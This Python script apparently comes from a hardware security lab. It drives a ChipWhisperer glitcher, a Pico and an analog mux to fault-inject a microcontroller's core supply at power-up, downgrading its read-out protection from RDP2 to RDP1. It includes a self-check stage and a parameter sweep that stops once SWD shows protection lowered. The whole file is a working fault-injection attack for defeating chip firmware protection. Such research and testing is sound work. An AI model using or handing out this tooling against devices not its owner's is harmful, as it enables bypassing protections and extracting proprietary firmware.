#!/usr/bin/env python
"""combined_downgrade.py - two-driver mux downgrade (RDP2->RDP1), staged.

Two drivers (see PLAN_two_driver_mux.md):
  * CW glitch SMA -> MAX4619 SELECT (pin 11)  : the fast VCAP dip (enable_only).
  * Pico (USB) -> MAX4619 EN (pin 6)          : feed-cut for a clean POR.

Per-shot choreography (plan 5):
  1. EN HIGH (feed cut) ; target_pwr OFF ; dwell -> clean POR (VCAP->0, VDD->0)
  2. target_pwr ON (VDD-rise = tio3 trigger) ; EN LOW (feed restored)
  3. CW glitch fires at ext_offset after VDD-rise -> SELECT dip -> corrupts RDP read
  4. SWD read OPTCR -> RDP==0xff means RDP1 landed.

FEED-RESTORE TIMING (critical): the feed must be restored within ~us of VDD-rise,
before the glitch at ext_offset (~192us). A host USB-serial '0' is milliseconds too
slow. So the SWEEP stage requires the Pico in VDD-SENSE AUTO mode (firmware restores
EN on VDD-rise in hardware); the host does NOT toggle EN per-shot there. SELFCHECK
(no glitch) may still drive EN over serial because its timing is not critical.

STAGES (safety: no attack glitch until you ask for it):
  * default      = SELFCHECK: power/feed choreography WITHOUT arming the glitch.
                   Confirms SWD locked (RDP2, expected) AND - if VDD_CH is set - that
                   VDD actually collapses to ~0 during the dwell (the real clean-POR
                   signal). No glitch fired.
  * DO_GLITCH=1  = SWEEP: arm the CW glitch and sweep ext x depth until RDP1.
                   Requires the Pico in VDD-sense AUTO mode (see above).

Prereqs: CH1 OFF VCAP (damps the dip). External 1.19V feed ON. CW SMA on pin 11.
         ST-Link on SWD. For VDD_CH check: a scope probe on VDD (e.g. C2).

Env: EXT_MIN(19200) EXT_MAX(19450) REPEAT(11) OFF_MS(200) MAXSHOTS(6000)
     SELFCHECK_N(10) DO_GLITCH(0) VDD_CH('' ) PICO_EN(1=host drives EN over serial)
Run: /home/tdaly/.cwvenv/bin/python combined_downgrade.py                 # selfcheck
     VDD_CH=C2 /home/tdaly/.cwvenv/bin/python combined_downgrade.py       # + POR check
     DO_GLITCH=1 /home/tdaly/.cwvenv/bin/python combined_downgrade.py     # sweep
"""
import os, sys, glob, time, subprocess
import chipwhisperer as cw
import serial
import fpb_jg_dump as J          # reuse proven SWD helpers (swd_try, rdp_of, NRST, ...)

EXT_MIN   = int(os.environ.get('EXT_MIN', 19200))
EXT_MAX   = int(os.environ.get('EXT_MAX', 19450))
REPEAT    = int(os.environ.get('REPEAT', 11))         # glitch depth (mux dip severity)
# DEPTHS: comma list to sweep (mux needs deeper than direct-crowbar's 11). e.g. "18,24,30,36"
DEPTHS    = [int(x) for x in os.environ.get('DEPTHS', str(REPEAT)).split(',') if x.strip()]
SHOTS_PER = int(os.environ.get('SHOTS_PER', 300))     # shots per depth across the ext window
EXT_STEP  = int(os.environ.get('EXT_STEP', 1))        # ext stride (coarse wide scan -> >1)
OFF_MS    = float(os.environ.get('OFF_MS', 200))
MAXSHOTS  = int(os.environ.get('MAXSHOTS', 6000))
SELFCHECK_N = int(os.environ.get('SELFCHECK_N', 10))
DO_GLITCH = os.environ.get('DO_GLITCH', '0') == '1'
VCAP_CH   = os.environ.get('VCAP_CH', '').strip()     # e.g. 'C1' - THE clean-POR signal
VDD_CH    = os.environ.get('VDD_CH', '').strip()      # e.g. 'C2' - informational only
# The Pico now does VDD-sense AUTO feed management in hardware (restores EN on
# VDD-rise within ~us). Default: let it. PICO_EN=1 forces legacy host serial EN
# toggling (MANUAL) - only for bench tests, never the sweep (too slow for the glitch).
PICO_EN   = os.environ.get('PICO_EN', '0') == '1'
# campaign knobs
WIDTH     = float(os.environ.get('WIDTH', 40))
OFFSET    = float(os.environ.get('OFFSET', -45))
CLKGEN    = float(os.environ.get('CLKGEN_MHZ', 100)) * 1e6
GLITCH_HP = os.environ.get('GLITCH_HP', '0') == '1'   # 1 -> add high-power crowbar (lp+hp)
NRST = J.NRST


def find_pico():
    for p in sorted(glob.glob('/dev/ttyACM*')):
        v = subprocess.run(['bash', '-c',
             f'udevadm info -q property -n {p} 2>/dev/null | grep -i ID_VENDOR_ID'],
             capture_output=True, text=True).stdout
        if '2e8a' in v.lower():
            return p
    return None


def pico_set(ser, high):
    """Drive mux EN. high=True -> '1' (feed cut); False -> '0' (feed on)."""
    if ser is None:
        return b''
    ser.reset_input_buffer()
    ser.write(b'1' if high else b'0')
    ser.flush()
    return ser.read_until(b'\n')          # firmware replies 'EN=<0|1>\n' (fix #2)


def pico_auto(ser):
    """Put the Pico in VDD-sense AUTO (hardware feed management)."""
    if ser is None:
        return b''
    ser.reset_input_buffer()
    ser.write(b'a'); ser.flush()
    return ser.read_until(b'\n')


def pava(sim, ch, meas='MEAN'):
    try:
        return float(sim.ask(f'{ch}:PAVA? {meas}').split(',')[-1].rstrip('V'))
    except Exception:
        return None


def cw_setup():
    scope = cw.scope()
    scope.clock.clkgen_freq = CLKGEN
    for _ in range(30):
        if scope.clock.adc_locked:
            break
        time.sleep(0.2)
    try:
        scope.clock.adc_src = 'clkgen_x1'; scope.clock.reset_adc()
        time.sleep(0.3)
    except Exception:
        pass
    # ADC/capture config (fix #3) - so scope.capture() waits bounded and trig is real
    scope.adc.samples = 24400; scope.adc.offset = 0
    scope.adc.basic_mode = 'rising_edge'; scope.adc.decimate = 10
    scope.adc.timeout = 0.5
    g = scope.glitch
    g.clk_src = 'clkgen'; g.output = 'enable_only'; g.trigger_src = 'ext_single'
    g.width = WIDTH; g.offset = OFFSET; g.repeat = REPEAT
    scope.io.glitch_lp = True; scope.io.glitch_hp = GLITCH_HP
    scope.trigger.triggers = 'tio3'; scope.io.tio3 = 'high_z'   # VDD-rise anchor
    scope.io.tio1 = True; scope.io.tio2 = 'high_z'              # BOOT0 HIGH (sys boot)
    setattr(scope.io, NRST, 'high_z')
    return scope


def one_shot(scope, ser, ext, do_glitch, sim=None, depth=None):
    """One attempt. Returns (rdp, trig, vcap_dwell, vdd_dwell).
    rdp=0xff => RDP1; None => SWD locked. *_dwell = mean mid-dwell (or None).
    VCAP collapsing to ~0 is THE clean-POR signal; VDD ~0.9V residual is benign."""
    g = scope.glitch
    # (1) feed cut + power off -> clean POR
    setattr(scope.io, NRST, 'high_z')
    if PICO_EN:
        pico_set(ser, True)                   # EN high: cut feed (host-timed; ok, slow)
    scope.io.target_pwr = False
    # measure partway through the dwell. Faster timebase + settle so the scope frame
    # sits INSIDE the dwell (avoids the free-running sync artifact).
    vcap_dwell = vdd_dwell = None
    if sim is not None and (VCAP_CH or VDD_CH):
        time.sleep(OFF_MS / 2000.)
        if VCAP_CH: vcap_dwell = pava(sim, VCAP_CH, 'MEAN')
        if VDD_CH:  vdd_dwell  = pava(sim, VDD_CH, 'MEAN')
        time.sleep(OFF_MS / 2000.)
    else:
        time.sleep(OFF_MS / 1000.)
    # (2) arm + power on; restore feed
    trig = False
    if do_glitch:
        g.ext_offset = ext
        if depth is not None: g.repeat = depth
        scope.arm()
    scope.io.target_pwr = True                # VDD rises -> tio3 trigger
    # In AUTO (PICO_EN=0) the Pico restores EN in hardware on VDD-rise. Only drive it
    # over serial when host-timing is acceptable (selfcheck, no glitch).
    if PICO_EN and not do_glitch:
        pico_set(ser, False)                  # EN low: restore feed
    if do_glitch:
        try:
            trig = not scope.capture()         # capture()==False => trigger fired
        except Exception:
            trig = False
    time.sleep(0.03)
    rdp = None
    if J.swd_try() is not None:
        try: rdp = J.rdp_of()
        except Exception: rdp = None
    return rdp, trig, vcap_dwell, vdd_dwell


def selfcheck(scope, ser, sim):
    probe = f'VCAP on {VCAP_CH}' if (sim and VCAP_CH) else \
            (f'VDD on {VDD_CH} only' if (sim and VDD_CH) else 'NO probe (POR not verified)')
    print(f'[.] SELFCHECK: {SELFCHECK_N} power/feed cycles, NO glitch armed  [{probe}]', flush=True)
    locked = 0; opened = 0; vcaps = []; vdds = []
    for i in range(1, SELFCHECK_N + 1):
        rdp, _, vcap, vdd = one_shot(scope, ser, EXT_MIN, do_glitch=False, sim=sim)
        if vcap is not None: vcaps.append(vcap)
        if vdd is not None: vdds.append(vdd)
        if rdp is None: locked += 1
        else:           opened += 1; print(f'    shot {i}: SWD OPEN rdp=0x{rdp:02x}', flush=True)
    print(f'[=] selfcheck: SWD locked {locked}/{SELFCHECK_N}, open {opened}/{SELFCHECK_N}', flush=True)
    if vdds:
        print(f'[=] dwell VDD (informational): mean={sum(vdds)/len(vdds):.3f}V  '
              f'worst(highest)={max(vdds):.3f}V  (~0.9V I/O back-feed is benign)', flush=True)
    if vcaps:                                      # VCAP collapse is THE clean-POR signal
        worst = max(vcaps)
        print(f'[=] dwell VCAP: mean={sum(vcaps)/len(vcaps):.3f}V  worst(highest)={worst:.3f}V', flush=True)
        if worst < 0.30:
            print('[+] CLEAN POR confirmed: VCAP (core) collapses to ~0 in the dwell '
                  '-> core fully de-powers -> option bytes reload on power-up.', flush=True)
        else:
            print(f'[!] VCAP stays up ({worst:.3f}V) - core NOT de-powered - feed not cut. '
                  'Check EN wiring / that the Pico is in AUTO before glitching.', flush=True)
    if locked == SELFCHECK_N:
        print('[+] chip locked at RDP2 as expected; power/feed choreography ran.', flush=True)
        if not (sim and VCAP_CH):
            print('    (set VCAP_CH=C1 with a probe on VCAP to verify the POR is clean - '
                  'VCAP is the real signal, not VDD.)', flush=True)
        print(f'    -> sweep (Pico VDD-sense AUTO): DO_GLITCH=1 {sys.argv[0]}', flush=True)
    elif opened:
        print('[!] SWD already OPEN - chip not at RDP2 (already downgraded?). Check state.', flush=True)


def sweep(scope, ser):
    if PICO_EN:
        print('[!] PICO_EN=1 during SWEEP: host EN toggling is too slow for the glitch. '
              'Put the Pico in VDD-sense AUTO and set PICO_EN=0.', flush=True)
        return False
    print(f'[.] SWEEP: ext {EXT_MIN}-{EXT_MAX}, depths={DEPTHS}, {SHOTS_PER} shots/depth '
          '(Pico VDD-sense AUTO restores the feed)', flush=True)
    span = EXT_MAX - EXT_MIN + 1
    total = 0; ntrig = 0
    for depth in DEPTHS:
        for i in range(SHOTS_PER):
            total += 1
            ext = EXT_MIN + ((i * EXT_STEP) % span)   # EXT_STEP stride (coarse wide scan)
            rdp, trig, _, _ = one_shot(scope, ser, ext, do_glitch=True, depth=depth)
            if trig: ntrig += 1
            if rdp == 0xff:
                print(f'[+] RDP1 LANDED depth={depth} ext={ext} ({ext/100:.2f}us) '
                      f'shot#{total} trig={ntrig}/{total}', flush=True)
                return True
            if total % 50 == 0:
                print(f'    ...{total} shots (depth={depth})  trig={ntrig}/{total}', flush=True)
    print(f'[!] did not land RDP1 (trig={ntrig}/{total})', flush=True)
    return False


def main():
    pico = find_pico()
    if not pico:
        print('[!] Pico CDC not found on USB'); return
    print(f'[.] Pico on {pico}  mode={"SWEEP" if DO_GLITCH else "SELFCHECK"}  '
          f'PICO_EN={int(PICO_EN)}', flush=True)
    ser = serial.Serial(pico, 115200, timeout=0.6); time.sleep(0.3)
    if PICO_EN:
        pico_set(ser, False)                  # legacy: host drives EN (MANUAL), feed on
    else:
        r = pico_auto(ser)                    # Pico manages feed in hardware (VDD-sense)
        print(f'[.] Pico -> {r.strip().decode(errors="replace")} (hardware feed management)', flush=True)
    sim = None
    if VCAP_CH or VDD_CH:
        try:
            import vxi11
            sim = vxi11.Instrument('10.11.13.220')
            if VCAP_CH:
                sim.write(f'{VCAP_CH}:TRA ON'); sim.write(f'{VCAP_CH}:VDIV 500MV')
                sim.write(f'{VCAP_CH}:CPL D1M'); sim.write(f'{VCAP_CH}:OFST 0V')
            if VDD_CH:
                sim.write(f'{VDD_CH}:TRA ON'); sim.write(f'{VDD_CH}:VDIV 1V')
                sim.write(f'{VDD_CH}:CPL D1M'); sim.write(f'{VDD_CH}:OFST 0V')
            sim.write('TDIV 1MS'); sim.write('TRMD AUTO')   # frame << dwell (no sync artifact)
            time.sleep(0.3)
        except Exception as e:
            print(f'[!] scope open failed ({e}); continuing without POR check', flush=True)
            sim = None
    scope = cw_setup()
    scope.io.target_pwr = True; time.sleep(0.3)
    try:
        if DO_GLITCH:
            sweep(scope, ser)
        else:
            selfcheck(scope, ser, sim)
    finally:
        if PICO_EN:
            pico_set(ser, False)
        ser.close()
        try: J.swd_release()
        except Exception: pass
        scope.io.target_pwr = False
        try: scope.dis()
        except Exception: pass


if __name__ == '__main__':
    main()
